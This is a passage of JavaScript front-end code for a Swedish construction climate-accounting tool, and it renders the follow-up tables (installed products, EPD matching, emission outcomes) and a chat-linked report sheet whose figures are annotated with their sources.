  if (lifeCycleBox) lifeCycleBox.onchange = () => toggleLifeCycle(lifeCycleBox.checked);
  if (!document.getElementById('dlBtn')) return;
  document.getElementById('dlBtn').onclick = () => {
    const blob = new Blob([fullReportMarkdown(state)], {type:'text/markdown'});
    const a = document.createElement('a'); a.href = URL.createObjectURL(blob); a.download = 'aida-rapport.md'; a.click();
  };
  document.getElementById('dlDocxBtn').onclick = async () => {
    const btn = document.getElementById('dlDocxBtn');
    btn.disabled = true; btn.textContent = 'Skapar dokument...';
    try {
      const r = await authFetch('/api/report/docx', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({markdown: fullReportMarkdown(state)})});
      if (!r.ok) { const d = await r.json(); alert('Fel: ' + d.error); return; }
      const blob = await r.blob();
      const today = new Date().toISOString().slice(0,10);
      const a = document.createElement('a'); a.href = URL.createObjectURL(blob); a.download = 'Aida_rapport_' + today + '.docx'; a.click();
    } catch(e) { alert('Fel: ' + e.message); }
    finally { btn.disabled = false; btn.innerHTML = '<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" style="vertical-align:-2px;margin-right:4px"><path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4"/><polyline points="7 10 12 15 17 10"/><line x1="12" y1="15" x2="12" y2="3"/></svg>Ladda ner Word (.docx)'; }
  };
}

// === The sheet (the Chatt mode, orchestration-redesign §12.2) ===
//
// Same four section renderers as the tabs, stacked in one column instead of
// hidden behind each other. The section list is data, so a fifth section (or the
// follow-up set in step 5) is a row here rather than a new render function.
//
// `ready` is what has to be true before the run can start, and it is the reason
// the empty state can offer a button at all: an empty section with no way to
// fill it would just be a scold. `action` is null when the prerequisite is
// missing, and then the text alone says what is needed.
// === Uppföljning (§12.6) ===
// The three renderers read st.followup, which the server computed. There is no
// arithmetic in here on purpose: the outcome figure ends up in a klimatredovisning
// and having two implementations of it, one per language, is how the sheet and
// the document end up disagreeing while both look authoritative.

const QUALITY_LABELS = {product: 'Produktspecifik EPD', generic: 'Generisk EPD',
                        typvarde: 'Kategorins typvärde', reuse: 'Återbruk',
                        none: 'Ingen träff'};

// The badge says what the figure rests on, in the same visual grammar as every
// other source badge on the page: filled and warm when it comes from a real
// declaration, outlined when it does not come from our sources at all.
function qualityBadge(quality) {
  const label = QUALITY_LABELS[quality] || QUALITY_LABELS.none;
  if (quality === 'product') return '<span class="source-badge source-verified" title="' + esc(label) + '">EPD</span>';
  if (quality === 'generic') return '<span class="source-badge source-verified" title="' + esc(label) + '">Generisk</span>';
  if (quality === 'reuse') return '<span class="type-badge type-reuse" title="' + esc(label) + '">Återbruk</span>';
  if (quality === 'typvarde') return '<span class="source-badge source-aggregate" title="' + esc(label) + '">Typvärde</span>';
  return '<span class="source-badge source-estimate" title="' + esc(label) + '">Ingen träff</span>';
}

function followupRows(st) {
  return (st.followup && st.followup.rows) || [];
}

function installeratHtml(st, cfg) {
  const rows = followupRows(st);
  const edit = !!(cfg && cfg.editable);
  let html = (cfg && cfg.hideTitle) ? '' : '<div class="section-title">Installerat</div>';
  html += '<div class="method-label">Vad som faktiskt sattes in, bredvid det som planerades</div>';
  html += '<div class="comp-card"><table class="comp-table"><thead><tr>'
        + '<th>Komponent</th><th>Installerad produkt</th><th>Mängd</th>'
        + '<th>Planerat</th><th>Transport (km)</th>'
        + '<th>Kostnad (SEK)</th><th>Prisunderlag</th></tr></thead><tbody>';
  rows.forEach(r => {
    const cid = r.component_id;
    const planned = (r.planned_quantity != null ? fmtNum(r.planned_quantity) + ' ' + esc(r.unit || '') : '—');
    html += '<tr>'
      + '<td><strong>' + esc(r.name) + '</strong></td>'
      + '<td>' + (edit ? asBuiltInput(cid, 'installed_name', r.installed_name, 'Installerad produkt för ' + r.name, 'text')
                       : esc(r.installed_name || '—')) + '</td>'
      + '<td>' + (edit ? asBuiltInput(cid, 'quantity', r.installed_quantity, 'Installerad mängd för ' + r.name, 'number')
                       : (r.installed_quantity != null ? fmtNum(r.installed_quantity) : '—'))
      + ' <span style="color:var(--kk-gray-500)">' + esc(r.installed_unit || '') + '</span></td>'
      + '<td style="color:var(--kk-gray-500)">' + planned + '</td>'
      // Recorded, never converted to emissions: that needs a mass per component
      // Aida does not have. The column exists because the outcome note promises
      // the figure ("Transporten (140 km) är inte omräknad"), and a note naming
      // a number the sheet cannot collect is a note about nothing.
      + '<td>' + (edit ? asBuiltInput(cid, 'transport_km', r.transport_km, 'Transportsträcka för ' + r.name, 'number')
                       : (r.transport_km != null ? fmtNum(r.transport_km) : '—')) + '</td>'
      + '<td>' + (edit ? asBuiltInput(cid, 'actual_cost', r.actual_cost_sek, 'Verklig kostnad för ' + r.name, 'number')
                       : (r.actual_cost_sek != null ? fmtNum(r.actual_cost_sek) : '—')) + '</td>'
      + '<td>' + (edit ? asBuiltInput(cid, 'cost_source', r.cost_source, 'Prisunderlag för ' + r.name, 'text')
                       : esc(r.cost_source || '—')) + '</td>'
      + '</tr>';
  });
  html += '</tbody></table></div>';
  return html;
}

function matchningHtml(st, cfg) {
  const rows = followupRows(st);
  const edit = !!(cfg && cfg.editable);
  let html = (cfg && cfg.hideTitle) ? '' : '<div class="section-title">Matchning</div>';
  html += '<div class="method-label">Vilken miljödeklaration som gäller för det installerade</div>';
  html += '<div class="comp-card"><table class="comp-table"><thead><tr>'
        + '<th>Komponent</th><th>Bunden deklaration</th><th>Underlag</th>'
        + '<th>kg CO₂e per enhet</th>' + (edit ? '<th></th>' : '') + '</tr></thead><tbody>';
  rows.forEach(r => {
    const e = r.epd;
    // An unbound row is not an error and is not styled as one. It goes to the
    // report as "uppskattad", which §12.6 names as a valid outcome.
    const bound = e ? esc(e.name || e.id) + (e.reg_no ? subLine('Reg.nr', esc(e.reg_no)) : '')
                    : '<span style="color:var(--kk-gray-500)">Ingen bunden ännu</span>';
    const per = (e && e.gwp_per_unit != null)
      ? fmtNum(e.gwp_per_unit) + ' / ' + esc(e.unit || '')
        + (e.gwp_basis === 'fossil' ? ' ' + gwpBasisBadge({gwp_basis: 'fossil'}) : '')
      : '<span style="color:var(--kk-gray-500)">—</span>';
    html += '<tr>'
      + '<td><strong>' + esc(r.name) + '</strong>'
      + (r.installed_name ? subLine('Installerat', esc(r.installed_name)) : '') + '</td>'
      + '<td>' + bound + '</td>'
      + '<td>' + qualityBadge(r.match_quality) + '</td>'
      + '<td>' + per + '</td>'
      + (edit ? '<td><button type="button" class="btn-na-cancel" onclick="openMatch(\'' + esc(r.component_id) + '\')">'
                + (e ? 'Byt' : 'Sök') + '</button></td>' : '')
      + '</tr>';
    if (edit) html += matchFormRow(r);
  });
  html += '</tbody></table></div>';
  return html;
}

// Which row has its search open, and what came back. One at a time, for the
// same reason the override editor is: two open searches in one table would let
// someone start in one and bind from the other.
let _matchOpen = null;
let _matchResults = [];
let _matchBusy = false;

function openMatch(cid) {
  if (cellsLocked()) return;
  _matchOpen = cid;
  _matchResults = [];
  refreshResults();
  const el = document.getElementById('matchQuery');
  if (el) { el.focus(); el.select(); }
}

function closeMatch() {
  _matchOpen = null;
  _matchResults = [];
  refreshResults();
}

function matchFormRow(r) {
  if (_matchOpen !== r.component_id) return '';
  const hint = _matchBusy ? 'Söker…'
    : (_matchResults.length ? 'Välj den produkt som faktiskt installerades.'
       : 'Sök på produktnamnet. Hittar du den inte, lämna raden obunden: den redovisas då som uppskattad.');
  let html = '<tr class="override-row"><td colspan="5">'
    + '<div class="override-form">'
    + '<div class="ov-note"><label for="matchQuery">Sök i EPD-registret</label>'
    + '<input id="matchQuery" type="text" value="' + esc(r.installed_name || r.name || '') + '"'
    + ' placeholder="Produktnamn, till exempel iQ Granit" onkeydown="if(event.key===\'Enter\'){event.preventDefault();runMatch();}"></div>'
    + '<div class="ov-actions">'
    + '<button type="button" class="btn-na-cancel" onclick="closeMatch()">Stäng</button>'
    + '<button type="button" class="btn-na-save" onclick="runMatch()">Sök</button>'
    + (r.epd ? '<button type="button" class="btn-na-cancel ov-clear" onclick="unbindEpd(\'' + esc(r.component_id) + '\')">Ta bort bindningen</button>' : '')
    + '</div>'
    + '<div class="override-hint" id="matchHint">' + esc(hint) + '</div>';
  if (_matchResults.length) {
    html += '<div class="match-results">';
    _matchResults.forEach(c => {
      html += '<button type="button" class="match-hit" onclick="bindMatch(\'' + esc(r.component_id)
        + '\',\'' + esc(c.id) + '\',\'' + esc(c.version || '') + '\')">'
        + '<span class="match-hit-name">' + esc(c.name) + ' ' + estimatedBadge(c) + '</span>'
        + '<span class="match-hit-meta">' + esc(c.owner || '') + (c.geo ? ' · ' + esc(c.geo) : '')
        + (c.reg_no ? ' · ' + esc(c.reg_no) : '') + '</span></button>';
    });
    html += '</div>';
  }
  return html + '</div></td></tr>';
}

async function runMatch() {
  const el = document.getElementById('matchQuery');
  const query = (el && el.value || '').trim();
  const hint = document.getElementById('matchHint');
  if (!query) {
    if (hint) { hint.className = 'override-hint bad'; hint.textContent = 'Skriv ett produktnamn att söka på.'; }
    return;
  }
  _matchBusy = true;
  if (hint) { hint.className = 'override-hint'; hint.textContent = 'Söker…'; }
  const epoch = analysisEpoch;
  try {
    const comp = (followupRows(effectiveState(state)).find(r => r.component_id === _matchOpen)) || {};
    const r = await authFetch('/api/match', {method: 'POST', headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({query: query, component_hint: comp.name || '', limit: 12})});
    const d = await r.json();
    _matchBusy = false;
    // Hits for a row in the analysis left behind; ids repeat across analyses,
    // so drawing them here would offer to bind them to the wrong component.
    if (epoch !== analysisEpoch) return;
    if (d.error) {
      if (hint) { hint.className = 'override-hint bad'; hint.textContent = d.error; }
      return;
    }
    _matchResults = d.candidates || [];
    refreshResults();
    if (!_matchResults.length) {
      const h2 = document.getElementById('matchHint');
      if (h2) h2.textContent = 'Inga träffar. Lämna raden obunden så redovisas den som uppskattad, '
                             + 'eller sök på ett kortare produktnamn.';
    }
  } catch (e) {
    _matchBusy = false;
    if (hint) { hint.className = 'override-hint bad'; hint.textContent = 'Sökningen misslyckades: ' + e.message; }
  }
}

function bindMatch(cid, epdId, version) {
  _matchOpen = null;
  _matchResults = [];
  return sendMutation('bind_epd', {component_id: cid, epd_id: epdId, version: version,
                                   match_quality: 'product'});
}

function unbindEpd(cid) {
  _matchOpen = null;
  _matchResults = [];
  return sendMutation('bind_epd', {component_id: cid, epd_id: null, match_quality: 'none'});
}

function utfallHtml(st, cfg) {
  const rows = followupRows(st);
  const t = (st.followup && st.followup.totals) || null;
  let html = (cfg && cfg.hideTitle) ? '' : '<div class="section-title">Utfall</div>';
  html += '<div class="method-label">Utfall mot baslinje och mot plan, GWP-GHG A1-A3 där deklarationen anger det</div>';
  if (t) {
    html += '<div class="summary">';
    html += '<div class="card"><div class="card-title">Utfall</div><div class="value">'
          + fmtNum(t.outcome_co2e_kg) + '</div><div class="sublabel">kg CO₂e</div></div>';
    html += '<div class="card"><div class="card-title">Mot baslinjen</div><div class="value">'
          + fmtNum(t.avoided_vs_baseline_kg) + '</div><div class="sublabel">kg CO₂e undveks</div></div>';
    html += '<div class="card"><div class="card-title">Mot planen</div><div class="value">'
          + (t.deviation_vs_plan_kg > 0 ? '+' : '') + fmtNum(t.deviation_vs_plan_kg)
          + '</div><div class="sublabel">kg CO₂e avvikelse</div></div>';
    html += '</div>';
    // The sentence that keeps the three cards honest. Without it the totals
    // read as covering the whole project, and a saving computed over three of
    // five components looks exactly like one computed over all five.
    if (t.rows_counted !== t.rows_total) {
      html += '<div class="method-label" style="color:var(--kk-dark-red)">Summorna gäller '
            + t.rows_counted + ' av ' + t.rows_total + ' komponenter. Utanför: '
            + esc((t.uncounted_names || []).join(', '))
            + '. Baslinje och plan är räknade över samma rader, så jämförelsen gäller.</div>';
    }
    if (t.cost_rows_counted) {
      html += '<div class="method-label">Kostnad: ' + fmtNum(t.actual_cost_sek) + ' SEK mot planerade '
            + fmtNum(t.planned_cost_sek) + ' SEK ('
            + (t.cost_difference_sek > 0 ? '+' : '') + fmtNum(t.cost_difference_sek) + ' SEK), över '
            + t.cost_rows_counted + ' komponenter med verkligt pris.</div>';
    }
    if ((t.cost_uncounted_names || []).length) {
      html += '<div class="method-label">Har verkligt pris men inget planerat, så kostnaden jämförs inte: '
            + esc(t.cost_uncounted_names.join(', ')) + '.</div>';
    }
  }
  html += '<div class="comp-card"><table class="comp-table"><thead><tr>'
        + '<th>Komponent</th><th>Utfall (kg)</th><th>Underlag</th>'
        + '<th>Baslinje (kg)</th><th>Planerat (kg)</th></tr></thead><tbody>';
  rows.forEach(r => {
    const outcome = r.outcome_co2e_kg != null
      ? fmtNum(r.outcome_co2e_kg)
      : '<span style="color:var(--kk-gray-500)">Räknas inte</span>';
    html += '<tr>'
      + '<td><strong>' + esc(r.name) + '</strong></td>'
      + '<td>' + outcome + (r.outcome_note ? subLine('Notering', esc(r.outcome_note)) : '') + '</td>'
      + '<td>' + qualityBadge(r.match_quality) + '</td>'
      + '<td>' + (r.baseline_co2e_kg != null ? fmtNum(r.baseline_co2e_kg) : '—')
      + overrideBadge(r.baseline_co2e_override) + '</td>'
      + '<td>' + (r.planned_co2e_kg != null ? fmtNum(r.planned_co2e_kg) : '—')
      + (r.planned_is_baseline ? subLine('Underlag', 'Inget alternativ valdes, så planen är baslinjen') : '')
      + (r.planned_kept ? subLine('Underlag', 'Behålls, som du har sagt') : '') + '</td>'
      + '</tr>';
  });
  html += '</tbody></table></div>';
  return html;
}

const SHEET_SECTIONS = [
  {key: 'projekt', title: 'Projektinformation', html: projektHtml,
   has: st => !!st.project,
   empty: 'Beskriv projektet i chatten, så förs det in här: byggnad, yta, och vad som ska göras.',
   ready: () => false, action: null},
  {key: 'baslinje', title: 'Baslinje (NollCO2-metoden)', html: baslinjeHtml,
   has: st => !!st.baseline,
   empty: 'Baslinjen räknas fram ur projektets komponenter och visar utsläppen om allt byggs nytt.',
   ready: st => !!st.project, action: {label: 'Räkna baslinje', fn: 'runBaseline'}},
  {key: 'alternativ', title: 'Jämförelse per komponent', html: alternativHtml,
   has: st => !!st.alternatives,
   empty: 'Aida söker återbruk och lägre nyproduktion per komponent, och jämför mot baslinjen.',
   ready: st => !!st.baseline, action: {label: 'Sök alternativ', fn: 'runAlternatives'}},
  {key: 'rapport', title: 'Rapport', html: rapportHtml,
   has: st => !!st.reportMarkdown,
   // A component without a choice counts as conventional, so the report can
   // be written as soon as there are alternatives (testgruppen 2026-10-12).
   empty: 'Rapporten kan skrivas när alternativen är klara. En komponent utan val räknas som konventionellt.',
   ready: st => !!(st.alternatives && st.alternatives.components.length),
   action: {label: 'Generera rapport', fn: 'generateReport'}},
];

// Follow-up is its own list, not a flag on the one above. The two sheets share
// only 'projekt', and the rest answer different questions: one is about what to
// build, the other about what got built. §12.1 puts baseline and plan in the
// outcome table as COLUMNS rather than as sections, which is why they are not
// repeated here.
const FOLLOWUP_SECTIONS = [
  {key: 'projekt', title: 'Projektinformation', html: projektHtml,
   has: st => !!st.project,
   empty: 'Beskriv projektet i chatten, så förs det in här: byggnad, yta, och vad som gjordes.',
   ready: () => false, action: null},
  {key: 'installerat', title: 'Installerat', html: installeratHtml,
   has: st => !!st.project,
   empty: 'När projektet är inläst listas komponenterna här, så du kan fylla i vad som faktiskt sattes in.',
   ready: () => false, action: null},
  {key: 'matchning', title: 'Matchning', html: matchningHtml,
   has: st => !!st.project,
   empty: 'Här binder du en miljödeklaration till varje installerad produkt.',
   ready: () => false, action: null},
  {key: 'utfall', title: 'Utfall', html: utfallHtml,
   has: st => !!st.project,
   empty: 'Utfallet räknas när något är registrerat som installerat.',
   ready: () => false, action: null},
  {key: 'redovisning', title: 'Klimatredovisning', html: rapportHtml,
   has: st => !!st.reportMarkdown,
   empty: 'Redovisningen skrivs ur utfallet, med källkvalitet per byggdel och osäkerheterna namngivna.',
   ready: st => !!(st.followup && st.followup.totals && st.followup.totals.rows_counted > 0),
   action: {label: 'Skriv klimatredovisning', fn: 'generateFollowupReport'}},
];

function sectionsForMode() {
  return isFollowup() ? FOLLOWUP_SECTIONS : SHEET_SECTIONS;
}

// Stegvis disables its confirm button synchronously, before any await, because
// the click starts minutes of work. The sheet needs the same: it is not redrawn
// until the run returns, so a second click would start a second pipeline against
// the same analysis. The redraw discards this disabled state, which is correct.
// A run started while Aida answers would put its section on a sheet her reply is
// about to replace, so it waits like every other change to the sheet (§13.5).
function sheetAction(btn, fn) {
  if (_sheetBusy()) return;
  btn.disabled = true;
  btn.style.opacity = '0.5';
  maybeAskForNotifications();
  window[fn]();
}

function sheetHtml(st, sections) {
  let html = '<div class="sheet">';
  (sections || SHEET_SECTIONS).forEach(sec => {
    const filled = sec.has(st);
    html += '<section class="sheet-section" id="sheet-' + sec.key + '">';
    html += '<div class="sheet-head"><h2>' + esc(sec.title) + '</h2>'
          + (filled ? '' : '<span class="sheet-pending">väntar</span>') + '</div>';
    if (filled) {
      html += sec.html(st, {hideTitle: true, editable: true});
    } else {
      const act = sec.ready(st) ? sec.action : null;
      html += '<div class="sheet-empty"><p>' + esc(sec.empty) + '</p>'
            + (act ? '<button class="btn" onclick="sheetAction(this, \'' + act.fn + '\')">' + esc(act.label) + '</button>' : '')
            + '</div>';
    }
    html += '</section>';
  });
  return html + '</div>';
}

// === The open sheet in Chatt (orchestration-redesign §13.2, §13.3) ===
//
// Blocks in the order they were written: Aida's text, tables and quotes, and the
// user's notes. The server has already judged every block Aida wrote, so this
// only draws. A {{cN}} becomes the claim's figure, and every figure is numbered
// and explained under its block: the source, or what an estimate rests on. The
// explanation stands in the text rather than in a tooltip, because a tooltip
// does not exist on a phone, and an estimate is allowed only if it says so.

const CLAIM_KIND_LABELS = {epd: 'EPD', boverket: 'Boverkets klimatdatabas', nollco2: 'NollCO2',
  riktlinje: 'Riktlinje', metod: 'Aidas metod', palats: 'Palats', web: 'Webben'};
const CLAIM_OPS = {add: 'plus', sub: 'minus', mul: 'gånger', div: 'delat med'};
const CLAIM_REF_RE = /\{\{\s*(c\d{1,3})\s*\}\}/g;

function emptySheet() { return {title: '', seq: 0, blocks: []}; }

function maxBlockId(sheet) {
  return ((sheet && sheet.blocks) || []).reduce((m, b) => Math.max(m, parseInt(String(b.id).slice(1), 10) || 0), 0);
}

// Only well-formed ids get buttons, since the id rides in a data attribute.
const SHEET_ID_RE = /^b\d{1,5}$/;
// The one editor open on the sheet. It lives outside the DOM so that Aida's
// reply, which redraws the sheet, does not throw away what is being typed.
// id is a block id, or 'new' for a note; value is text, or a table's cells.
let sheetDraft = null;

// The sheet Aida sends back was read from the one sent with the question. A note
// written while she was answering is not in it, so it is carried over, with a new
// id if one of her blocks took the old one.
// A section of the calculation placed here in the meantime is carried over too,
// where it stood rather than last, and never twice. What is carried over gets a
// new id, since one minted here can repeat one she minted in the same turn, and
// a section is placed after what preceded it by that new id.
function mergeSheet(incoming, local) {
  const sheet = {title: incoming.title || '', seq: incoming.seq || 0, blocks: incoming.blocks.slice()};
  const kept = new Set(sheet.blocks.filter(b => b.author === 'user').map(b => b.id));
  const placed = new Map(sheet.blocks.filter(b => b.type === 'model').map(b => [(b.content || {}).section, b.id]));
  const renamed = new Map();
  const mine = (local && local.blocks) || [];
  mine.forEach((b, i) => {
    if (b.type === 'model') {
      const section = (b.content || {}).section;
      if (placed.has(section)) { renamed.set(b, placed.get(section)); return; }
      sheet.seq = Math.max(sheet.seq, maxBlockId(sheet)) + 1;
      const before = mine.slice(0, i).map(p => renamed.has(p) ? {id: renamed.get(p)} : p);
      sheet.blocks.splice(_placeAfter(sheet, before), 0, Object.assign({}, b, {id: 'b' + sheet.seq}));
      renamed.set(b, 'b' + sheet.seq);
      return;
    }
    if (b.author !== 'user' || kept.has(b.id)) return;
    sheet.seq = Math.max(sheet.seq, maxBlockId(sheet)) + 1;
    sheet.blocks.push(Object.assign({}, b, {id: 'b' + sheet.seq}));
    renamed.set(b, 'b' + sheet.seq);
  });
  return sheet;
}

// Right after the nearest of `before` that Aida's sheet has, past any suggestion
// for it; at the end when there is none.
function _placeAfter(sheet, before) {
  for (let k = before.length - 1; k >= 0; k--) {
    const at = sheet.blocks.findIndex(s => s.id === before[k].id);
    if (at < 0) continue;
    let pos = at + 1;
    while (pos < sheet.blocks.length && sheet.blocks[pos].type === 'suggestion'
           && (sheet.blocks[pos].content || {}).target === before[k].id) pos++;
    return pos;
  }
  return sheet.blocks.length;
}

function _claimsById(block) {
  const byId = {};
  (block.claims || []).forEach(c => { if (c && c.id) byId[c.id] = c; });
  return byId;
}

function claimNoteText(c, byId) {
  // Grounds are the model's own words and often end in a full stop already.
  const bare = s => esc(String(s || '').trim().replace(/[.!?:;,]+$/, ''));
  if (!c) return 'Påståendet saknas.';
  if (c.basis === 'source') {
    const s = c.source || {};
    return esc(CLAIM_KIND_LABELS[s.kind] || 'Källa') + (s.ref ? ', ' + esc(s.ref) : '') + '.';
  }
  if (c.basis === 'user') return 'Från dig.';
  if (c.basis === 'estimate') return 'Uppskattning: ' + bare((c.estimate || {}).grounds) + '.';
  const d = c.derived || {};
  const parts = (d.from || []).map(id => byId[id] ? esc(byId[id].display) : esc(id));
  let txt = 'Räknat: ' + parts.join(' ' + esc(CLAIM_OPS[d.op] || d.op || '') + ' ') + '.';
  if (c.effective === 'estimate') {
    txt += ' En uppskattning, eftersom det bygger på: ' + (c.grounds || []).map(bare).join('; ') + '.';
  }
  return txt;
}

// Every {{cN}} in sanitized html becomes its figure. Only the text between tags
// is touched: a reference inside a link would otherwise put markup into an
// attribute. `numbering` spans the block, so a claim cited twice keeps one number.
function withClaims(html, byId, numbering) {
  return html.split(/(<[^>]*>)/).map(part => part.charAt(0) === '<' ? part : part.replace(CLAIM_REF_RE, (m, id) => {
    if (!(id in numbering.map)) { numbering.order.push(id); numbering.map[id] = numbering.order.length; }
    const c = byId[id];
    if (!c) return '<span class="claim claim-missing">[saknas]</span>';
    const estimate = c.effective === 'estimate';
    return '<span class="claim' + (estimate ? ' claim-estimate' : '') + '">' + esc(c.display)
      + (estimate ? ' <span class="source-badge source-estimate">uppskattning</span>' : '')
      + '<sup class="claim-ref">' + numbering.map[id] + '</sup></span>';
  })).join('');
}

function claimNotesHtml(byId, numbering) {
  if (!numbering.order.length) return '';
  return '<ol class="claim-notes">'
    + numbering.order.map(id => '<li>' + claimNoteText(byId[id], byId) + '</li>').join('') + '</ol>';
}

// A block's content with its figures and their notes, or '' for a type there is
// no renderer for. Suggestions draw their content through this too.
function blockBodyHtml(block) {
  const c = block.content || {};
  const byId = _claimsById(block);
  const numbering = {order: [], map: {}};
  let body = '';
  if (block.type === 'text') {
    body = '<div class="sheet-text">' + withClaims(renderMd(c.markdown || ''), byId, numbering) + '</div>';
  } else if (block.type === 'note') {
    // The user's own words, never read as claims.
    body = '<div class="sheet-block-who">Din anteckning</div><div class="sheet-text">' + renderMd(c.markdown || '') + '</div>';
  } else if (block.type === 'table') {
    const cell = (tag, t) => '<' + tag + '>' + withClaims(esc(t), byId, numbering) + '</' + tag + '>';
    body = '<div class="sheet-table-wrap"><table class="sheet-table"><thead><tr>'
      + (c.columns || []).map(h => cell('th', h)).join('') + '</tr></thead><tbody>'
      + (c.rows || []).map(r => '<tr>' + r.map(t => cell('td', t)).join('') + '</tr>').join('')
      + '</tbody></table></div>';
  } else if (block.type === 'quote') {
    body = '<blockquote class="sheet-quote"><p>' + esc(c.text || '') + '</p>'
      + '<footer>' + esc(c.label || '') + '</footer></blockquote>';
  } else {
    return '';
  }
  return body + claimNotesHtml(byId, numbering);
}

function sheetBlockHtml(block, st) {
  if (block.type === 'suggestion') return suggestionHtml(block);
  if (block.type === 'model') return modelBlockHtml(block, st);
  const editing = !!sheetDraft && sheetDraft.id === block.id && SHEET_ID_RE.test(String(block.id))
    && ['text', 'table', 'note'].includes(block.type);
  const body = editing ? blockEditorHtml(block) : blockBodyHtml(block);
  if (!body) return '';
  const edited = block.author !== 'user' && block.user_edited && !editing
    ? '<div class="sheet-block-who sheet-block-edited">Ändrad av dig</div>' : '';
  return '<div class="sheet-block sheet-block-' + block.type + '" id="blk-' + esc(block.id) + '">'
    + (editing ? '' : blockActionsHtml(block)) + edited + body + '</div>';
}

// A section of the calculation, drawn from AnalysisState by the same renderer
// as in Stegvis (§13.6). The block only holds its place on the sheet. It has no
// buttons: it changes when the calculation does, and it would come straight
// back if removed. A section that has lost its content, as alternatives do on a
// full baseline rerun, shows what it is waiting for, with the button to get it.
function modelBlockHtml(block, st) {
  const sec = SHEET_SECTIONS.find(s => s.key === (block.content || {}).section);
  if (!sec || !st) return '';
  return '<div class="sheet-block sheet-block-model" id="blk-' + esc(block.id) + '">' + sheetHtml(st, [sec]) + '</div>';
}

// Each section with content stands once on the sheet. It is put last when it
// first has content and stays there, so what Aida writes after it follows it.
// An analysis from before the sheet gets its sections the same way, in
// SHEET_SECTIONS order. They are derived on every load and saved with the next
// change, never merely because the analysis was opened.
function withModelBlocks(sheet, st) {
  const base = (sheet && Array.isArray(sheet.blocks)) ? sheet : emptySheet();
  const placed = new Set(base.blocks.filter(b => b.type === 'model').map(b => (b.content || {}).section));
  const missing = SHEET_SECTIONS.filter(sec => sec.has(st) && !placed.has(sec.key));
  if (!missing.length) return base;
  const out = {title: base.title || '', seq: Math.max(base.seq || 0, maxBlockId(base)), blocks: base.blocks.slice()};
  missing.forEach(sec => {
    out.seq += 1;
    out.blocks.push({id: 'b' + out.seq, type: 'model', author: 'aida', user_edited: false,
                     content: {section: sec.key}, claims: [], at: new Date().toISOString()});
  });
  return out;
}

// The sections not yet on the sheet, shown after it as they are in Stegvis, so
// the next step's button is there once a project exists.
function sectionsLeft(sheet) {
  const placed = new Set(((sheet && sheet.blocks) || []).filter(b => b.type === 'model').map(b => (b.content || {}).section));
  return SHEET_SECTIONS.filter(sec => !placed.has(sec.key));
}

// Plain words, not icons: the label says what happens. A quote is the source's
// own words and is not edited here, but removing it is still the user's call.
function blockActionsHtml(block) {
  if (!SHEET_ID_RE.test(String(block.id))) return '';
  const act = (fn, label) => '<button type="button" class="sheet-act" data-block="' + block.id
    + '" onclick="' + fn + '(this.dataset.block)">' + label + '</button>';
  return '<div class="sheet-block-actions">' + (block.type === 'quote' ? '' : act('editSheetBlock', 'Ändra'))
    + act('removeSheetBlock', 'Ta bort') + '</div>';
}

// Aida's change to a block the user edited (§13.5), drawn the way the block
// would look if accepted, and waiting for the user's word.
function suggestionHtml(block) {
  const c = block.content || {};
  if (!['text', 'table', 'quote'].includes(c.type)) return '';
  const inner = blockBodyHtml({type: c.type, content: c.content || {}, claims: block.claims || []});
  const ok = SHEET_ID_RE.test(String(block.id));
  const act = (fn, cls, label) => '<button type="button" class="btn' + cls + '" data-block="' + block.id
    + '" onclick="' + fn + '(this.dataset.block)">' + label + '</button>';
  return '<div class="sheet-block sheet-block-suggestion" id="blk-' + esc(block.id) + '">'
    + '<div class="sheet-block-who">Aidas förslag till ändring av blocket ovan</div>' + inner
    + (ok ? '<div class="note-actions">' + act('acceptSuggestion', '', 'Godta ändringen') + ' '
      + act('declineSuggestion', ' btn-secondary', 'Avböj') + '</div>' : '') + '</div>';
}

function blockEditorHtml(block) {
  const v = sheetDraft.value;
  let field;
  if (block.type === 'table') {
    const input = (r, c, t) => '<input class="note-input sheet-cell-input" data-r="' + r + '" data-c="' + c
      + '" value="' + esc(t) + '" oninput="draftCell(this)">';
    field = '<div class="sheet-table-wrap"><table class="sheet-table sheet-table-edit"><thead><tr>'
      + v.columns.map((t, c) => '<th>' + input(-1, c, t) + '</th>').join('') + '</tr></thead><tbody>'
      + v.rows.map((row, r) => '<tr>' + row.map((t, c) => '<td>' + input(r, c, t) + '</td>').join('') + '</tr>').join('')
      + '</tbody></table></div>';
  } else {
    const rows = Math.min(14, Math.max(3, String(v).split('\n').length + 1));
    field = '<textarea class="note-input" rows="' + rows + '" oninput="sheetDraft.value = this.value">'
      + esc(v) + '</textarea>';
  }
  const hint = block.type === 'note' ? ''
    : '<p class="sheet-edit-hint">Tal du lämnar som de står behåller sin källa. Det du skriver själv märks som ditt.</p>';
  return field + hint + '<div class="note-actions"><button type="button" class="btn" onclick="saveSheetEdit()">Spara</button> '
    + '<button type="button" class="btn btn-secondary" onclick="cancelSheetEdit()">Avbryt</button></div>';
}

// A block being edited shows its figures as plain text, since a förvaltare edits
// words and not references. On save each figure left exactly as it stood gets
// its reference back, and with it its source. A figure the user changed is theirs.
function editableText(src, byId) {
  return String(src || '').replace(CLAIM_REF_RE, (m, id) => byId[id] && byId[id].display ? byId[id].display : m);
}

// Two figures can look alike and still have different sources. While they are
// all still there, they get their references back in order. When one of them was
// changed, the one left is known by the words beside it, and without such a
// match it stays plain: a figure without its source beats one with the wrong one.
function restoreRefs(text, original, byId) {
  const out = String(text), src = String(original || '');
  const plain = editableText(src, byId);
  const refs = [];
  let shift = 0;
  for (const m of src.matchAll(CLAIM_REF_RE)) {
    const c = byId[m[1]];
    if (!c || !c.display) continue;
    refs.push({id: m[1], display: c.display, at: m.index + shift});
    shift += c.display.length - m[0].length;
  }
  const near = (s, at, len) => [s.slice(Math.max(0, at - 12), at), s.slice(at + len, at + len + 12)];
  const taken = [], next = {};
  for (const r of refs) {
    const len = r.display.length;
    const spots = _figuresAt(out, r.display)
      .filter(q => q >= (next[r.display] || 0) && taken.every(t => q + len <= t.at || q >= t.at + t.len));
    const [before, after] = near(plain, r.at, len);
    const p = _figuresAt(plain, r.display).length === _figuresAt(out, r.display).length ? spots[0]
      : spots.find(q => { const [b, a] = near(out, q, len); return b === before || a === after; });
    if (p === undefined) continue;
    taken.push({at: p, len, id: r.id});
    next[r.display] = p + len;
  }
  // From the end, so each position still holds. Built in pieces: two braces in
  // a row would be read by Jinja.
